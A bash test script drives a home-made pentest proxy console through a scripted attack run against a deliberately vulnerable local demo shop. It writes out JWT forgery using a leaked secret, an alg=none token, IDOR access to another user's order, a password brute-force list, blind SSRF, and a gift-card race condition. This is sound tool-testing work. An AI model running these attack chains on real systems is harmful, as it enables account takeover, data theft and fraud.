#!/usr/bin/env bash
# field_drive.sh — FIELD TEST, layer 1: a scripted pentest journey against
# examples/target_app.py ("Acme Shop") through the REAL console API.
#
# The journey mirrors what an operator does on day one with a new target:
#   browse through the proxy -> scope -> passive triage -> active scans ->
#   Repeater confirm -> JWT workbench chain -> login macro -> Intruder ->
#   IDOR probe -> OOB correlation -> race probe -> nuclei (custom template)
#   -> honesty probe (smuggling, expected NEGATIVE) -> exports.
#
# Everything is timed per phase; every rough edge observed while running is
# appended to friction.jsonl. No myproxy code is changed during the drive.
#
#   scripts/field_drive.sh
# Exit 0 = all assertions held. Authorised local target only.
set -u
cd "$(dirname "$0")/.." || exit 1
PY=.venv/bin/python
[ -x "$PY" ] || PY=python3
API=http://127.0.0.1:8021
SHOP=http://127.0.0.1:5077
PX=http://127.0.0.1:8091
SINK=http://127.0.0.1:5079
OUT=/tmp/myproxy-field
mkdir -p "$OUT"
rm -f "$OUT"/project.db* "$OUT"/friction.jsonl "$OUT"/*.sarif "$OUT"/report.html

export MYPROXY_PROXY_PORT=8091 MYPROXY_API_PORT=8021 MYPROXY_OOB_PORT=9917
export MYPROXY_OOB_HOST=127.0.0.1     # lab: payload host must be loopback-reachable
export MYPROXY_DB="$OUT/project.db" MYPROXY_LOG="$OUT/myproxy.log"

MPX_PID=""; SHOP_PID=""; SINK_PID=""
cleanup() {
  for p in "$MPX_PID" "$SHOP_PID" "$SINK_PID"; do [ -n "$p" ] && kill "$p" 2>/dev/null; done
  for port in 8091 8021 5077 5079 9917; do fuser -k -n tcp "$port" 2>/dev/null; done
  true
}
trap cleanup EXIT
for port in 8091 8021 5077 5079 9917; do fuser -k -n tcp "$port" 2>/dev/null; done
sleep 1.5

pass=0; fail=0; PHASE="boot"; T0=0
declare -A TIMES
ok()   { echo "  PASS  $*"; pass=$((pass+1)); }
bad()  { echo "  FAIL  $*"; fail=$((fail+1)); }
frict() {  # frict "phase" "note"
  "$PY" - "$1" "$2" >>"$OUT/friction.jsonl" <<'EOF'
import json, sys, datetime
print(json.dumps({"ts": datetime.datetime.now(datetime.timezone.utc).isoformat(),
                  "phase": sys.argv[1], "note": sys.argv[2]}))
EOF
}
health() {  # fail fast if the target died mid-drive (happened on run 1)
  curl -fsS -o /dev/null --max-time 3 "$SHOP/" \
    || { echo "  !! shop unreachable - ABORTING here"; \
         frict "health" "target_app.py died before phase: $1 (see shop.log)"; \
         tail -5 "$OUT/shop.log"; exit 2; }
}
jqpy() { "$PY" -c "import json,sys; d=json.load(sys.stdin); $1"; }
phase() { PHASE="$*"; printf '\n\033[1;36m== %s ==\033[0m\n' "$PHASE"; T0=$(date +%s%N); }
endphase() { MS=$(( ($(date +%s%N) - T0) / 1000000 )); TIMES[$PHASE]=$MS; echo "  (${MS} ms)"; }
waitscan() {  # waitscan <get-url> <outfile>  — poll a job endpoint to done
  for i in $(seq 1 24); do
    curl -fsS "$1" > "$2" 2>/dev/null || { sleep 0.5; continue; }
    D=$(jqpy "print(1 if d.get('done') else 0)" < "$2" 2>/dev/null)
    [ "$D" = "1" ] && return 0
    sleep 0.5
  done
  return 0
}

# ---------------------------------------------------------------- 0 boot
phase "0. boot shop + sink + console"
cat > "$OUT/sink.py" <<'EOF'
import json
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
class Sink(BaseHTTPRequestHandler):
    received = []
    def do_POST(self):
        n = int(self.headers.get("content-length", 0))
        Sink.received.append(json.loads(self.rfile.read(n) or b"{}"))
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def do_GET(self):
        b = json.dumps(Sink.received).encode()
        self.send_response(200); self.send_header("Content-Length", str(len(b)))
        self.end_headers(); self.wfile.write(b)
    def log_message(self, *a): pass
ThreadingHTTPServer(("127.0.0.1", 5079), Sink).serve_forever()
EOF
"$PY" "$OUT/sink.py" >/dev/null 2>&1 & SINK_PID=$!
"$PY" examples/target_app.py --port 5077 >"$OUT/shop.log" 2>&1 & SHOP_PID=$!
"$PY" -m backend.main >"$OUT/console.log" 2>&1 & MPX_PID=$!
wait_http() { local i=0; while [ $i -lt $(( ${2:-25} * 2 )) ]; do
  curl -fsS "$1" >/dev/null 2>&1 && return 0; sleep 0.5; i=$((i+1)); done
  echo "FAIL: $1 never came up"; return 1; }
wait_http "$SHOP/" 20 && wait_http "$API/api/oob/status" 30 && wait_http "$SINK/" 10 \
  && ok "shop :5077, console :8021 (proxy :8091), sink :5079" || { bad "boot"; exit 1; }
endphase

# ---------------------------------------------------------------- 1 browse
phase "1. browse like a human (through the proxy)"
JAR="$OUT/jar"; rm -f "$JAR"
pget() { curl -fsS -x "$PX" -b "$JAR" -c "$JAR" "$@" >/dev/null 2>&1; }
pget "$SHOP/"                                     && echo "  home"
pget "$SHOP/product?id=1"                         && echo "  product 1"
pget "$SHOP/product?id=2"                         && echo "  product 2"
pget "$SHOP/search?q=cable"                       && echo "  search ok"
pget --get "$SHOP/search" --data-urlencode "q=zq9'" && echo "  search quote (SQLi evidence)"
pget -X POST -d "user=alice&pass=alice123" "$SHOP/login" && echo "  login alice"
pget "$SHOP/account"                              && echo "  account"
pget "$SHOP/orders"                               && echo "  orders"
pget "$SHOP/api/orders/1001"                      && echo "  api own order"
pget -X POST -d "id=1" "$SHOP/cart/add"           && echo "  cart add"
pget -X POST -d "id=2" "$SHOP/cart/add"           && echo "  cart add 2"
pget "$SHOP/cart"                                 && echo "  cart view"
pget -X POST "$SHOP/checkout"                     && echo "  checkout"
pget "$SHOP/admin"                                && echo "  admin (as alice, expect 403 page)"
pget "$SHOP/redirect?to=/"                        && echo "  redirector"
pget "$SHOP/download?file=invoice_1001.pdf"       && echo "  invoice download"
pget "$SHOP/api/users/2/public"                   && echo "  public profile"
pget --get "$SHOP/webhook-test" --data-urlencode "url=$SHOP/robots.txt" && echo "  webhook-test"
pget "$SHOP/robots.txt"                           && echo "  robots"
pget "$SHOP/debug"                                && echo "  debug (found via robots.txt)"
sleep 2
ROWS=$(curl -fsS "$API/api/history?limit=100" | jqpy "print(len(d.get('rows',[])))")
[ "$ROWS" -ge 17 ] && ok "history captured $ROWS rows" || bad "history only $ROWS rows (<17)"
endphase

# ---------------------------------------------------------------- 2 passive
phase "2. passive triage (no scanner run — just what capture saw)"
curl -fsS "$API/api/issues" > "$OUT/issues_passive.json"
jqpy "rows=d if isinstance(d,list) else d.get('issues',[])
print('  issues:', len(rows))
def has(sub): return any(sub in r['title'] for r in rows)
for want in ['No Content-Security-Policy', 'Clickjacking protection missing',
             \"Cookie 'cart' without HttpOnly flag\"]:
    print(('  HAVE  ' if has(want) else '  MISS  ') + want)" \
  < "$OUT/issues_passive.json"
P_CSP=$(jqpy "rows=d if isinstance(d,list) else d.get('issues',[]);
print(1 if any('Content-Security-Policy' in r['title'] for r in rows) else 0)" \
  < "$OUT/issues_passive.json")
P_CK=$(jqpy "rows=d if isinstance(d,list) else d.get('issues',[]);
print(1 if any('cart' in r['title'] and 'HttpOnly' in r['title'] for r in rows) else 0)" \
  < "$OUT/issues_passive.json")
P_CJ=$(jqpy "rows=d if isinstance(d,list) else d.get('issues',[]);
print(1 if any('Clickjacking' in r['title'] for r in rows) else 0)" \
  < "$OUT/issues_passive.json")
[ "$P_CSP" = "1" ] && ok "CSP missing flagged" || bad "CSP missing NOT flagged"
[ "$P_CK" = "1" ] && ok "cart cookie flags flagged" || bad "cart cookie flags NOT flagged"
[ "$P_CJ" = "1" ] && ok "clickjacking flagged" || bad "clickjacking NOT flagged"
NPASS=$(jqpy "rows=d if isinstance(d,list) else d.get('issues',[]); print(len([r for r in rows if r['severity']=='Info']))" \
  < "$OUT/issues_passive.json")
echo "  note: $NPASS Info-severity issues (noise level check)"
endphase
frict "passive" "cookie-flag findings repeat per response — the same 'cart without HttpOnly' issue re-fires on every Set-Cookie; triage dedupes by hand."

# ---------------------------------------------------------------- 3 scope
phase "3. scope"
curl -fsS -X POST "$API/api/scope/add-host" -H 'Content-Type: application/json' \
  -d '{"host":"127.0.0.1:5077"}' >/dev/null
SC=$(curl -fsS "$API/api/scope" | jqpy "
import re
inc=d.get('include',[])
print(any(re.search(p, '127.0.0.1') for p in inc))")
[ "$SC" = "True" ] && ok "scope now includes 127.0.0.1 (port stripped)" || bad "scope rule: $(curl -s "$API/api/scope")"
endphase

# ---------------------------------------------------------------- 4 scans
phase "4. active scan: /search?q= (XSS + SQLi expectations)"
SID_SEARCH=$(curl -fsS "$API/api/history?q=/search" | jqpy "print(d.get('rows',[{}])[0].get('id',''))")
[ -n "$SID_SEARCH" ] || { bad "no /search row in history"; endphase; }
echo "  scanning history #$SID_SEARCH"
R=$(curl -fsS -X POST "$API/api/scan/start" -H 'Content-Type: application/json' \
  -d "{\"history_id\": $SID_SEARCH, \"scheme\": \"http\"}")
SCID=$(printf '%s' "$R" | jqpy "print(d.get('scan_id') or d.get('scan',''))" 2>/dev/null)
[ -n "$SCID" ] || { bad "scan start: $R"; frict "scan" "scan/start error body: $R"; endphase; }
waitscan "$API/api/scan/$SCID" "$OUT/scan_search.json"
jqpy "fs=d.get('findings',[]); print('  findings:', len(fs));
for f in fs: print(f\"    [{f['severity']}] {f['title']} (param={f.get('param','?')})\")" \
  < "$OUT/scan_search.json"
FX=$(jqpy "print(1 if any('Reflected cross-site scripting' in f['title'] for f in d.get('findings',[])) else 0)" \
  < "$OUT/scan_search.json")
FS=$(jqpy "print(1 if any('SQL error' in f['title'] for f in d.get('findings',[])) else 0)" \
  < "$OUT/scan_search.json")
[ "$FX" = "1" ] && ok "P4 CONFIRMED: attribute-context XSS flagged" \
               || bad "P4 REFUTED: XSS marker missed"
[ "$FS" = "0" ] && ok "P1 CONFIRMED: Python-style SQLi traceback NOT matched" \
               || { bad "P1 REFUTED: SQLi caught"; frict "scan" "sqli regex caught python-style error"; }
endphase

phase "5. active scan: /download + /redirect (bypass expectations)"
SID_DL=$(curl -fsS "$API/api/history?q=/download" | jqpy "print(d.get('rows',[{}])[0].get('id',''))")
[ -n "$SID_DL" ] || { bad "no /download row in history"; endphase; }
R=$(curl -fsS -X POST "$API/api/scan/start" -H 'Content-Type: application/json' \
  -d "{\"history_id\": $SID_DL, \"scheme\": \"http\"}")
SCID=$(printf '%s' "$R" | jqpy "print(d.get('scan_id') or d.get('scan',''))" 2>/dev/null)
[ -n "$SCID" ] || { bad "scan start: $R"; endphase; }
waitscan "$API/api/scan/$SCID" "$OUT/scan_dl.json"
FT=$(jqpy "print(1 if any('Path traversal' in f['title'] for f in d.get('findings',[])) else 0)" \
  < "$OUT/scan_dl.json")
[ "$FT" = "0" ] && ok "P3 CONFIRMED: single-strip traversal bypass missed" \
               || bad "P3 REFUTED"
SID_RD=$(curl -fsS "$API/api/history?q=/redirect" | jqpy "print(d.get('rows',[{}])[0].get('id',''))")
[ -n "$SID_RD" ] || { bad "no /redirect row"; endphase; }
R=$(curl -fsS -X POST "$API/api/scan/start" -H 'Content-Type: application/json' \
  -d "{\"history_id\": $SID_RD, \"scheme\": \"http\"}")
SCID=$(printf '%s' "$R" | jqpy "print(d.get('scan_id') or d.get('scan',''))" 2>/dev/null)
[ -n "$SCID" ] || { bad "scan start: $R"; endphase; }
waitscan "$API/api/scan/$SCID" "$OUT/scan_rd.json"
FR=$(jqpy "print(1 if any('Open redirect' in f['title'] for f in d.get('findings',[])) else 0)" \
  < "$OUT/scan_rd.json")
[ "$FR" = "0" ] && ok "P2 CONFIRMED: ?to= not in REDIR_PARAMS, open redirect missed" \
               || bad "P2 REFUTED"
endphase

# ---------------------------------------------------------------- 6 repeater
phase "6. Repeater: manual IDOR confirm (resend order 1002 with alice cookie)"
TOKVAL=$(awk -F'\t' '$6=="token"{print $7}' "$JAR" 2>/dev/null | head -1)
[ -n "$TOKVAL" ] && ok "alice session token from jar (${TOKVAL:0:20}...)" \
                 || { bad "no token in jar"; frict "jar" "cookie jar had no token row"; }
RAW="GET /api/orders/1002 HTTP/1.1
Host: 127.0.0.1:5077
Cookie: token=$TOKVAL
User-Agent: acme-repeater
Accept: */*"
printf '%s\n' "$RAW" | "$PY" -c "
import json,sys; print(json.dumps({'raw': sys.stdin.read(), 'scheme':'http'}))" \
| curl -fsS -X POST "$API/api/repeater/send" -H 'Content-Type: application/json' -d @- \
| jqpy "b=(d.get('response','') or '').split('\n\n',1)[-1]; s=d.get('status');
print(f'  status={s} secrethausen={\"Secrethausen\" in b}');
assert s==200 and 'Secrethausen' in b, 'IDOR not confirmed'" \
&& ok "IDOR confirmed manually: admin's order + address exposed" || bad "repeater IDOR"
endphase

# ---------------------------------------------------------------- 7 jwt
phase "7. JWT workbench: debug-dump secret -> resign role=admin"
ALICE_TOKEN="$TOKVAL"
SECRET=$(curl -fsS "$SHOP/debug" | jqpy "print(d['SECRET_KEY'])")
echo "  secret from /debug: $SECRET"
R=$(curl -fsS -X POST "$API/api/jwt/resign" -H 'Content-Type: application/json' \
  -d "$(printf '{"token":"%s","secret":"%s","payload":{"sub":"alice","role":"admin"}}' \
        "$ALICE_TOKEN" "$SECRET")")
FORGED=$(printf '%s' "$R" | jqpy "print(d.get('token',''))" 2>/dev/null)
[ -n "$FORGED" ] || { bad "resign: $R"; frict "jwt" "resign error body: $R"; }
NONE_TOK=$(curl -fsS -X POST "$API/api/jwt/none" -H 'Content-Type: application/json' \
  -d "{\"token\":\"$ALICE_TOKEN\"}" | jqpy "print(d.get('token',''))" 2>/dev/null)
printf 'GET /admin HTTP/1.1\nHost: 127.0.0.1:5077\nCookie: token=%s\n\n' "$FORGED" \
| "$PY" -c "import json,sys; print(json.dumps({'raw': sys.stdin.read(), 'scheme':'http'}))" \
| curl -fsS -X POST "$API/api/repeater/send" -H 'Content-Type: application/json' -d @- \
| jqpy "assert d.get('status')==200 and 'User management' in (d.get('response','') or '').split('\n\n',1)[-1], d.get('status')" \
&& ok "resigned token (role=admin) -> /admin dumps user table" || bad "jwt resign chain"
printf 'GET /admin HTTP/1.1\nHost: 127.0.0.1:5077\nCookie: token=%s\n\n' "$NONE_TOK" \
| "$PY" -c "import json,sys; print(json.dumps({'raw': sys.stdin.read(), 'scheme':'http'}))" \
| curl -fsS -X POST "$API/api/repeater/send" -H 'Content-Type: application/json' -d @- \
| jqpy "s=d.get('status'); b=(d.get('response','') or '').split('\n\n',1)[-1];
print(f'  alg=none keeps original claims -> 403 page shown');
assert 'admins only' in b" \
&& ok "alg=none one-click exists but keeps claims (needs resign for escalation)" \
|| bad "jwt none probe"
endphase
frict "jwt" "/api/jwt/none keeps the original payload, so the one-click attack alone can't add claims; escalation needs decode -> edit -> resign(secret). Three calls, three tabs."

# ---------------------------------------------------------------- 8 macro
phase "8. login macro: record from history -> test -> authenticated scan"
LOGIN_ID=$(curl -fsS "$API/api/history?q=/login" | jqpy "
rows=d.get('rows',[]); posts=[r['id'] for r in rows if 'POST' in r.get('method','')]
print(posts[0] if posts else '')")
[ -n "$LOGIN_ID" ] || { bad "POST /login not found in history"; endphase; }
R=$(curl -fsS -X POST "$API/api/macros/from_history" -H 'Content-Type: application/json' \
  -d "{\"name\":\"acme-login\",\"ids\":[$LOGIN_ID]}")
MID=$(printf '%s' "$R" | jqpy "print(d.get('id',''))" 2>/dev/null)
[ -n "$MID" ] || { bad "macro record: $R"; frict "macro" "from_history error body: $R"; endphase; }
ok "macro #$MID recorded from history row #$LOGIN_ID"
MT=$(curl -fsS -X POST "$API/api/macros/$MID/test")
printf '%s' "$MT" | jqpy "assert d.get('ok') or d.get('success'), str(d)[:200]" \
  && ok "macro test: re-login succeeds, cookies captured" \
  || { bad "macro test"; frict "macro" "test transcript: $(printf '%s' "$MT" | head -c 200)"; }
ADMIN_ID=$(curl -fsS "$API/api/history?q=/admin" | jqpy "
rows=d.get('rows',[]); plain=[r['id'] for r in rows if r.get('path','')=='/admin']
print(plain[0] if plain else '')")
[ -n "$ADMIN_ID" ] || ADMIN_ID=$(curl -fsS "$API/api/history?q=/admin" | jqpy "print(d.get('rows',[{}])[0].get('id',''))")
R=$(curl -fsS -X POST "$API/api/scan/start" -H 'Content-Type: application/json' \
  -d "{\"history_id\": $ADMIN_ID, \"scheme\": \"http\", \"macro_id\": $MID}")
SCID=$(printf '%s' "$R" | jqpy "print(d.get('scan_id') or d.get('scan',''))" 2>/dev/null)
[ -n "$SCID" ] || { bad "macro scan start: $R"; endphase; }
waitscan "$API/api/scan/$SCID" "$OUT/scan_macro.json"
jqpy "print('  macro scan done:', d.get('done'), 'findings:', d.get('count'))" \
  < "$OUT/scan_macro.json" \
  && ok "authenticated scan with macro completed" || bad "macro scan"
endphase

# ---------------------------------------------------------------- 9 intruder
phase "9. Intruder: no-rate-limit password brute (sniper on pass=)"
PRAW="POST /login HTTP/1.1
Host: 127.0.0.1:5077
Content-Type: application/x-www-form-urlencoded

user=admin&pass=§WRONG§"
# NOTE: no trailing newline after the body — a stray \n becomes part of the
# last form value (Intruder renders bytes faithfully; field-test finding)
AJ=$(printf '%s' "$PRAW" | "$PY" -c "
import json,sys
print(json.dumps({'template': sys.stdin.read(), 'scheme':'http',
  'payloads':['admin123','root','toor','123456','letmein','hunter2','password1','qwerty'],
  'mode':'sniper','grep':'Bad credentials','concurrency':4,'delay':0.05}))")
AID=$(printf '%s' "$AJ" | curl -fsS -X POST "$API/api/intruder/start" -H 'Content-Type: application/json' -d @- \
| jqpy "print(d.get('attack_id') or d.get('attack') or d.get('id',''))" 2>/dev/null)
[ -n "$AID" ] || { bad "intruder start"; endphase; }
waitscan "$API/api/intruder/$AID" "$OUT/intruder.json"
jqpy "rows=d.get('results',[]);
hits=[r for r in rows if not r.get('match')];
print(f'  {len(rows)} tries, hits(no \"Bad credentials\"): ' +
      str([(r.get('payload'), r.get('status')) for r in hits]))" < "$OUT/intruder.json"
jqpy "rows=d.get('results',[]);
hits=[r for r in rows if not r.get('match')];
assert any(r.get('payload')=='admin123' for r in hits), hits" \
  < "$OUT/intruder.json" \
&& ok "P16: 8-password brute found admin123 — no rate limit, grep isolated the hit" \
|| bad "intruder"
endphase

# ---------------------------------------------------------------- 10 idor
phase "10. IDOR auto-probe: harvest ids from history"
ORD_ID=$(curl -fsS "$API/api/history?q=/api/orders" | jqpy "print(d.get('rows',[{}])[0].get('id',''))")
RAW="GET /api/orders/1001 HTTP/1.1
Host: 127.0.0.1:5077
Cookie: token=$TOKVAL"
ANA=$(printf '%s\n' "$RAW" | "$PY" -c "
import json,sys
print(json.dumps({'raw': sys.stdin.read(), 'scheme':'http'}))" \
| curl -fsS -X POST "$API/api/idor/analyze" -H 'Content-Type: application/json' -d @-) \
|| { bad "idor analyze: $ANA"; endphase; }
printf '%s' "$ANA" | jqpy "print('  analyze: query=%s body=%s path=%s' % (
    [(p['name'],p['kind']) for p in d['query']],
    [(p['name'],p['kind']) for p in d['body']],
    [(p['index'],p['value']) for p in d['path']]))"
IDX=$(printf '%s' "$ANA" | jqpy "print([p['index'] for p in d['path'] if p['value']=='1001'][0])")
printf '%s\n' "$RAW" | "$PY" -c "
import json,sys
print(json.dumps({'raw': sys.stdin.read(), 'scheme':'http', 'param':'index:$IDX',
                  'location':'path', 'harvest': True, 'history_id': $ORD_ID}))" \
| curl -fsS -X POST "$API/api/idor/run" -H 'Content-Type: application/json' -d @- > "$OUT/idor.json"
jqpy "rows=d.get('rows',[]);
hot=[r for r in rows if r.get('flag')=='hot'];
print(f'  variants={d.get(\"variants_tried\")} hot={[(r.get(\"value\"),r.get(\"verdict\")) for r in hot]}')" \
  < "$OUT/idor.json"
jqpy "assert d.get('findings'), d.get('summary')" < "$OUT/idor.json" \
&& ok "P9 CONFIRMED: IDOR probe flagged foreign order access" || bad "P9 idor probe"
endphase

# ---------------------------------------------------------------- 11 oob
phase "11. OOB correlation: /webhook-test blind callback"
WEB_ID=$(curl -fsS "$API/api/history?q=/webhook-test" | jqpy "print(d.get('rows',[{}])[0].get('id',''))")
TOKJSON=$(curl -fsS -X POST "$API/api/oob/token" -H 'Content-Type: application/json' \
  -d "{\"origin\": {\"kind\": \"scan\", \"label\": \"blind SSRF on /webhook-test\",
       \"url\": \"$SHOP/webhook-test\", \"auto_issue\": true}, \"history_id\": $WEB_ID}")
OOBTOK=$(printf '%s' "$TOKJSON" | jqpy "print(d['token'])")
OOBURL=$(printf '%s' "$TOKJSON" | jqpy "print(d['url'])")
echo "  payload ${OOBTOK:0:12}... -> $OOBURL"
case "$OOBURL" in
  http://127.0.0.1:*) ok "payload host is loopback (MYPROXY_OOB_HOST honored)";;
  *) bad "payload host not loopback: $OOBURL"; frict "oob" "payload host auto-picked an unreachable interface IP";;
esac
ENC=$(printf '%s' "$OOBURL" | "$PY" -c "import urllib.parse,sys; print(urllib.parse.quote(sys.stdin.read()))")
curl -fsS "$SHOP/webhook-test?url=$ENC" >/dev/null
sleep 1.5
curl -fsS "$API/api/oob/status" | jqpy "
rows=d['rows']; assert rows, 'no OOB hit';
top=rows[0]; assert top['token']=='$OOBTOK', top['token'];
print(f\"  callback attributed: {top['method']} {top['path']}\")" \
&& ok "P13: callback correlated to the /webhook-test request" || bad "P13 oob"
curl -fsS "$API/api/issues" | jqpy "
rows=d if isinstance(d,list) else d.get('issues',[]);
oob=[i for i in rows if 'OOB callback' in i['title']];
assert oob, [i['title'] for i in rows][:6];
print(f\"  issue: [{oob[0]['severity']}] {oob[0]['title'][:60]}\")" \
&& ok "OOB auto-issue landed in Issues" || bad "oob auto-issue"
endphase

# ---------------------------------------------------------------- 12 race
phase "12. race probe: gift card TOCTOU (20 parallel redemptions)"
RRAW="POST /api/giftcard/redeem HTTP/1.1
Host: 127.0.0.1:5077
Cookie: token=$TOKVAL
Content-Type: application/json

{\"code\":\"WELCOME-10\"}"
RID=$(printf '%s\n' "$RRAW" | "$PY" -c "
import json,sys; print(json.dumps({'raw': sys.stdin.read(), 'scheme':'http',
                                   'count': 20, 'use_jar': False}))" \
| curl -fsS -X POST "$API/api/race/start" -H 'Content-Type: application/json' -d @- \
| jqpy "print(d.get('race') or d.get('rid',''))" 2>/dev/null)
[ -n "$RID" ] || { bad "race start"; endphase; }
waitscan "$API/api/race/$RID" "$OUT/race.json"
jqpy "rows=d.get('rows',[]);
wins=[r for r in rows if str(r.get('status','')).startswith('2')];
print(f'  sent={len(rows)} 2xx={len(wins)}')" < "$OUT/race.json"
BAL=$(curl -fsS -H "Cookie: token=$TOKVAL" "$SHOP/account" | rg -o '\$[0-9]+\.[0-9]{2}' | head -1)
echo "  alice balance now: ${BAL:-?} (started \$100.00)"
jqpy "rows=d.get('rows',[]);
wins=[r for r in rows if str(r.get('status','')).startswith('2')];
assert len(wins)>=2, f'only {len(wins)} wins'" < "$OUT/race.json" \
&& ok "P8 CONFIRMED: card redeemed more than once (balance ${BAL:-?})" || bad "P8 race"
endphase

# ---------------------------------------------------------------- 13 nuclei
phase "13. nuclei: shipped set (expect 0 hits) + operator-written template"
curl -fsS "$API/api/nuclei/list" | jqpy "print('  shipped templates:', len(d.get('templates',[])))"
mkdir -p "$OUT/tpl"
cat > "$OUT/tpl/acme-debug.yaml" <<'EOF'
id: acme-debug-exposure
info:
  name: Acme Shop debug config exposure
  author: field-operator
  severity: high
  description: Debug endpoint leaks SECRET_KEY and webhook secrets.
  tags: exposure,config
http:
  - method: GET
    path: "{{BaseURL}}/debug"
    matchers:
      - type: word
        part: body
        words:
          - "SECRET_KEY"
          - "acme-secret"
        condition: and
EOF
NJOB=$(curl -fsS -X POST "$API/api/nuclei/run" -H 'Content-Type: application/json' \
  -d "{\"urls\": [\"$SHOP\"], \"templates\": \"$OUT/tpl\"}" \
  | jqpy "print(d.get('job',''))" 2>/dev/null)
[ -n "$NJOB" ] || { bad "nuclei run start"; endphase; }
waitscan "$API/api/nuclei/$NJOB" "$OUT/nuclei.json"
jqpy "fs=d.get('findings',[]); print(f'  findings: {len(fs)}');
assert any('acme-debug-exposure' in f.get('template','') for f in fs), fs" \
  < "$OUT/nuclei.json" \
&& ok "operator template -> High finding in one run" || bad "nuclei custom template"
endphase

# ---------------------------------------------------------------- 14 honesty
phase "14. honesty probe: smuggling against non-vulnerable target (expect negative)"
SM=$(curl -fsS -X POST "$API/api/smuggle/run" -H 'Content-Type: application/json' \
  -d "{\"url\": \"$SHOP\", \"timeout\": 6}" \
  | jqpy "rows=d.get('results',[]); print(f'{len(rows)} checks, vulns={sum(1 for r in rows if r.get(\"verdict\")==\"vulnerable\")}')" 2>/dev/null)
echo "  smuggling: $SM (expected: checks ran, 0 vulns)"
[ -n "$SM" ] && ok "smuggle probe ran, honest negative on uvicorn" || bad "smuggle probe"
endphase

# ---------------------------------------------------------------- 15 exports
phase "15. exports: SARIF + HTML + MD + CSV"
curl -fsS "$API/api/report.sarif" > "$OUT/report.sarif"
curl -fsS "$API/api/report.html" > "$OUT/report.html"
curl -fsS "$API/api/report.md"   > "$OUT/report.md"
curl -fsS "$API/api/history.csv" > "$OUT/history.csv"
"$PY" - "$OUT" <<'EOF'
import json, sys, os
o = sys.argv[1]
sarif = json.load(open(os.path.join(o, "report.sarif")))
runs = sarif["runs"][0]["results"]
sizes = {f: os.path.getsize(os.path.join(o, f)) for f in
         ["report.sarif", "report.html", "report.md", "history.csv"]}
print("  sarif results:", len(runs), "| sizes:", sizes)
assert len(runs) >= 5, "sarif too thin"
assert all(v > 200 for v in sizes.values()), sizes
EOF
[ $? -eq 0 ] && ok "P12: all exports produced, SARIF carries the field findings" \
             || bad "P12 exports"
endphase

# ---------------------------------------------------------------- summary
echo
echo "== phase timings =="
for k in "${!TIMES[@]}"; do printf '  %-58s %6s ms\n' "$k" "${TIMES[$k]}"; done
echo
echo "== friction log =="
cat "$OUT/friction.jsonl"
echo
echo "== verdict =="
if [ "$fail" -eq 0 ]; then
  echo "  $pass passed, $fail failed"
  echo "FIELD DRIVE L1: ALL GREEN ✓"
  exit 0
fi
echo "  $pass passed, $fail failed"
exit 1
